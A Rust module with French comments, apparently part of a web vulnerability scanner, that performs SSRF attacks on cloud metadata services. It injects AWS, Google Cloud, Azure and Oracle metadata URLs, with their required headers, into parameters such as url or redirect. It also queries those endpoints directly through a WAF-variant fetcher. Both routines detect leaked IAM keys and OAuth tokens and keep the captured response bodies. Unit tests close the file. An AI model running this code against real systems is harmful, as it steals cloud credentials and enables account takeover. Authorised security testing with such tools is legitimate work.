//! SSRF (Server-Side Request Forgery) pour cloud metadata
//!
//! Teste 5 payloads ciblés sur les endpoints de métadonnées cloud :
//! - AWS EC2 metadata (credentials IAM)
//! - Google Cloud metadata (service account tokens)
//! - Azure metadata (access tokens)
//! - Oracle Cloud metadata
//! - Alibaba Cloud metadata

use dashmap::DashMap;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, OnceLock};
use url::Url;

/// Budget de payloads SSRF par host (séparé de LFI)
static SSRF_BUDGETS: OnceLock<Arc<DashMap<String, AtomicUsize>>> = OnceLock::new();
static METADATA_BUDGETS: OnceLock<Arc<DashMap<String, AtomicUsize>>> = OnceLock::new();

fn get_ssrf_budgets() -> &'static Arc<DashMap<String, AtomicUsize>> {
    SSRF_BUDGETS.get_or_init(|| Arc::new(DashMap::new()))
}

fn get_metadata_budgets() -> &'static Arc<DashMap<String, AtomicUsize>> {
    METADATA_BUDGETS.get_or_init(|| Arc::new(DashMap::new()))
}

pub(crate) fn consume_ssrf_budget(host: &str, amount: usize) {
    let budgets = get_ssrf_budgets();
    let entry = budgets.entry(host.to_string()).or_insert_with(|| {
        AtomicUsize::new(crate::config::SSRF_BUDGET_PER_HOST)
    });
    
    // Compare-exchange loop comme WAF consume_variant_budget pour éviter race condition
    loop {
        let current = entry.load(Ordering::Relaxed);
        if current == 0 {
            break;
        }
        let to_sub = amount.min(current);
        let new_val = current - to_sub;
        match entry.compare_exchange_weak(current, new_val, Ordering::Relaxed, Ordering::Relaxed) {
            Ok(_) => break,
            Err(_) => continue, // Retry sur contention
        }
    }
}

pub(crate) fn get_remaining_ssrf_budget(host: &str) -> usize {
    let budgets = get_ssrf_budgets();
    budgets.get(host)
        .map(|e| e.load(Ordering::Relaxed))
        .unwrap_or(crate::config::SSRF_BUDGET_PER_HOST)
}

pub(crate) fn consume_metadata_budget(host: &str, amount: usize) {
    let budgets = get_metadata_budgets();
    let entry = budgets.entry(host.to_string()).or_insert_with(|| {
        AtomicUsize::new(crate::config::METADATA_BUDGET_PER_HOST)
    });
    
    loop {
        let current = entry.load(Ordering::Relaxed);
        if current == 0 {
            break;
        }
        let to_sub = amount.min(current);
        let new_val = current - to_sub;
        match entry.compare_exchange_weak(current, new_val, Ordering::Relaxed, Ordering::Relaxed) {
            Ok(_) => break,
            Err(_) => continue,
        }
    }
}

pub(crate) fn get_remaining_metadata_budget(host: &str) -> usize {
    let budgets = get_metadata_budgets();
    budgets.get(host)
        .map(|e| e.load(Ordering::Relaxed))
        .unwrap_or(crate::config::METADATA_BUDGET_PER_HOST)
}

/// Endpoints de métadonnées cloud (credentials IAM/tokens) avec leurs headers requis
/// Format: (endpoint, header_name_optionnel, header_value_optionnel)
const CLOUD_METADATA_ENDPOINTS: &[(&str, Option<&str>, Option<&str>)] = &[
    // AWS EC2 metadata - IAM credentials (pas de header requis)
    ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", None, None),
    
    // AWS EC2 user-data (souvent contient secrets)
    ("http://169.254.169.254/latest/user-data", None, None),
    
    // Google Cloud metadata - service account token (NÉCESSITE le header Metadata-Flavor)
    ("http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token", Some("Metadata-Flavor"), Some("Google")),
    
    // Azure metadata - access token (NÉCESSITE le header Metadata)
    ("http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", Some("Metadata"), Some("true")),
    
    // Oracle Cloud metadata (pas de header requis)
    ("http://169.254.169.254/opc/v1/instance/", None, None),
];

/// Paramètres suspects pour SSRF
const SSRF_PARAMS: &[&str] = &[
    "url", "uri", "link", "fetch", "proxy", "redirect", "callback",
    "webhook", "api", "endpoint", "target", "destination", "source",
];

/// Indicateurs de succès SSRF cloud dans la réponse
const SSRF_SUCCESS_INDICATORS: &[&str] = &[
    // AWS credentials (très spécifiques - structure IAM EC2)
    "\"AccessKeyId\"",
    "\"SecretAccessKey\"",
    "\"Token\"",
    "\"Expiration\"",
    "\"Code\" : \"Success\"",
    "\"Type\" : \"AWS-HMAC\"",
    "\"LastUpdated\"",
    
    // Google Cloud (spécifique - format metadata server)
    "\"access_token\":\"ya29",      // Google tokens commencent par ya29
    "\"token_type\":\"Bearer\"",
    "\"expires_in\":",
    
    // Azure (spécifique - structure OAuth2 Azure)
    "\"access_token\":\"eyJ0",      // Azure JWT tokens
    "\"client_id\":",
    "\"resource\":\"https://management.azure.com",
    
    // Oracle Cloud (spécifique - structure OCI)
    "\"compartmentId\":",
    "\"availabilityDomain\":",
    "\"shape\":",
];

/// Génère tous les payloads SSRF pour une URL donnée (limité par params)
pub fn generate_ssrf_payloads(url: &str, max_params: usize) -> Vec<(String, Option<String>, Option<String>)> {
    let mut payloads = Vec::new();
    
    // Parse l'URL pour extraire les paramètres
    let Ok(parsed_url) = Url::parse(url) else {
        return payloads;
    };
    
    let mut params_tested = 0;
    
    // Pour chaque paire query param
    for (param_name, _param_value) in parsed_url.query_pairs() {
        // Budget atteint
        if params_tested >= max_params {
            break;
        }
        
        // Vérifie si le paramètre est suspect
        if !SSRF_PARAMS.iter().any(|p| param_name.to_lowercase().contains(p)) {
            continue;
        }
        
        params_tested += 1;
        
        // Génère les payloads : chaque endpoint cloud avec ses headers
        for (endpoint, header_name, header_value) in CLOUD_METADATA_ENDPOINTS {
            // Remplace la valeur du paramètre par l'endpoint cloud
            let mut new_url = parsed_url.clone();
            new_url.query_pairs_mut().clear().extend_pairs(
                parsed_url.query_pairs().map(|(k, v)| {
                    if k == param_name {
                        (k, (*endpoint).into())
                    } else {
                        (k, v)
                    }
                })
            );
            
            payloads.push((
                new_url.to_string(),
                header_name.map(|s| s.to_string()),
                header_value.map(|s| s.to_string()),
            ));
        }
    }
    
    payloads
}

/// Vérifie si une réponse indique un succès SSRF (métadonnées cloud lues)
pub fn is_ssrf_success(response_body: &str) -> bool {
    // Si le body est trop petit, probablement pas des métadonnées
    if response_body.len() < 20 {
        return false;
    }
    
    // Vérifie la présence d'indicateurs de métadonnées cloud
    SSRF_SUCCESS_INDICATORS.iter().any(|indicator| {
        response_body.contains(indicator)
    })
}

/// Teste tous les payloads SSRF sur une URL suspecte (avec budget host séparé)
pub async fn test_ssrf(
    pool: &crate::fetch::FingerprintPool,
    concurrency: &crate::concurrency::ConcurrencyControl,
    url: &str,
    host: &str,
) -> Result<Vec<(String, String)>, crate::errors::FetchError> {
    use tokio::task::JoinSet;
    
    // Check budget SSRF restant pour ce host (séparé de LFI)
    let budget_remaining = get_remaining_ssrf_budget(host);
    if budget_remaining == 0 {
        return Ok(Vec::new());
    }
    
    // Génère les payloads (limité par config)
    let payloads = generate_ssrf_payloads(url, crate::config::LFI_SSRF_MAX_PARAMS_PER_URL);
    
    if payloads.is_empty() {
        return Ok(Vec::new());
    }
    
    // Réserver le budget d'un coup pour éviter race conditions
    let to_test = payloads.len().min(budget_remaining);
    consume_ssrf_budget(host, to_test);
    
    // Parallélisation interne avec JoinSet (fan-out 8)
    let mut set = JoinSet::new();
    let mut findings = Vec::new();
    
    for (payload_url, header_name, header_value) in payloads.into_iter().take(to_test) {
        // Limiter la concurrence interne (fan-out 8) AVANT de spawn
        while set.len() >= 8 {
            if let Some(Ok(Some(finding))) = set.join_next().await {
                findings.push(finding);
            }
        }
        
        let pool = pool.clone();
        let concurrency = concurrency.clone();
        let host = host.to_string();
        
        set.spawn(async move {
            let headers_slice: Vec<(&str, &str)> = match (header_name.as_ref(), header_value.as_ref()) {
                (Some(name), Some(value)) => vec![(name.as_str(), value.as_str())],
                _ => vec![],
            };
            
            match crate::pipeline::fetch_limited_with_headers(&pool, &concurrency, &host, &payload_url, &headers_slice).await {
                Ok(response) if response.is_success() => {
                    let body = response.text().unwrap_or_default();
                    if is_ssrf_success(&body) {
                        Some((payload_url, body))
                    } else {
                        None
                    }
                }
                _ => None,
            }
        });
    }
    
    // Collecter tous les résultats restants
    while let Some(result) = set.join_next().await {
        if let Ok(Some(finding)) = result {
            findings.push(finding);
        }
    }
    
    Ok(findings)
}

/// Teste directement les endpoints metadata (sans paramètre SSRF)
/// Utile si le serveur lui-même tourne sur une instance cloud
pub async fn test_direct_metadata(
    pool: &crate::fetch::FingerprintPool,
    host: &str,
) -> Result<Vec<(String, String)>, crate::errors::FetchError> {
    use tokio::task::JoinSet;
    
    // Check budget metadata restant
    let budget_remaining = get_remaining_metadata_budget(host);
    if budget_remaining == 0 {
        return Ok(Vec::new());
    }
    
    // Réserver budget (5 endpoints)
    let to_test = CLOUD_METADATA_ENDPOINTS.len().min(budget_remaining);
    consume_metadata_budget(host, to_test);
    
    // JoinSet pour paralléliser + collecter même en cas de timeout partiel
    let mut set = JoinSet::new();
    
    for (endpoint, header_name, header_value) in CLOUD_METADATA_ENDPOINTS.iter().take(to_test) {
        let pool = pool.clone();
        let endpoint = endpoint.to_string();
        let headers: Vec<(String, String)> = match (header_name, header_value) {
            (Some(name), Some(value)) => vec![(name.to_string(), value.to_string())],
            _ => vec![],
        };
        
        set.spawn(async move {
            let headers_slice: Vec<(&str, &str)> = headers.iter()
                .map(|(k, v)| (k.as_str(), v.as_str()))
                .collect();
            
            match crate::waf::fetch_with_variants_and_headers(&pool, &endpoint, &headers_slice).await {
                Ok(response) if response.is_success() => {
                    let body = response.text().unwrap_or_default();
                    if is_ssrf_success(&body) {
                        Some((endpoint, body))
                    } else {
                        None
                    }
                }
                _ => None,
            }
        });
    }
    
    // Collecter avec timeout global 10s, préserver findings partiels
    let mut findings = Vec::new();
    let deadline = tokio::time::sleep(std::time::Duration::from_secs(10));
    tokio::pin!(deadline);
    
    loop {
        // Sortir immédiatement si toutes les tâches sont terminées
        if set.is_empty() {
            break;
        }
        
        tokio::select! {
            _ = &mut deadline => break,
            Some(result) = set.join_next() => {
                if let Ok(Some(finding)) = result {
                    findings.push(finding);
                }
            }
            else => break,
        }
    }
    
    Ok(findings)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_generate_ssrf_payloads() {
        let url = "https://example.com/api?url=http://google.com&id=123";
        let payloads = generate_ssrf_payloads(url, 2); // Test avec max 2 params
        
        // Avec 2 params max et 1 seul suspect (url), génère 5 endpoints cloud
        assert!(payloads.len() <= 10); // Max théorique si 2 params suspects
        assert!(!payloads.is_empty());
        
        // Vérifie qu'on a bien des endpoints cloud
        assert!(payloads.iter().any(|(p, _, _)| p.contains("169.254.169.254")));
    }

    #[test]
    fn test_is_ssrf_success() {
        // AWS credentials typiques
        let aws_response = r#"{"AccessKeyId":"AKIA...","SecretAccessKey":"...","Token":"..."}"#;
        assert!(is_ssrf_success(aws_response));
        
        // Google Cloud token
        let gcp_response = r#"{"access_token":"ya29...","expires_in":3599,"token_type":"Bearer"}"#;
        assert!(is_ssrf_success(gcp_response));
        
        // Azure token
        let azure_response = r#"{"access_token":"eyJ0...","client_id":"...","resource":"..."}"#;
        assert!(is_ssrf_success(azure_response));
        
        // Contenu non-metadata
        assert!(!is_ssrf_success("<!DOCTYPE html><html>..."));
        assert!(!is_ssrf_success("Not found"));
        assert!(!is_ssrf_success(""));
    }
}
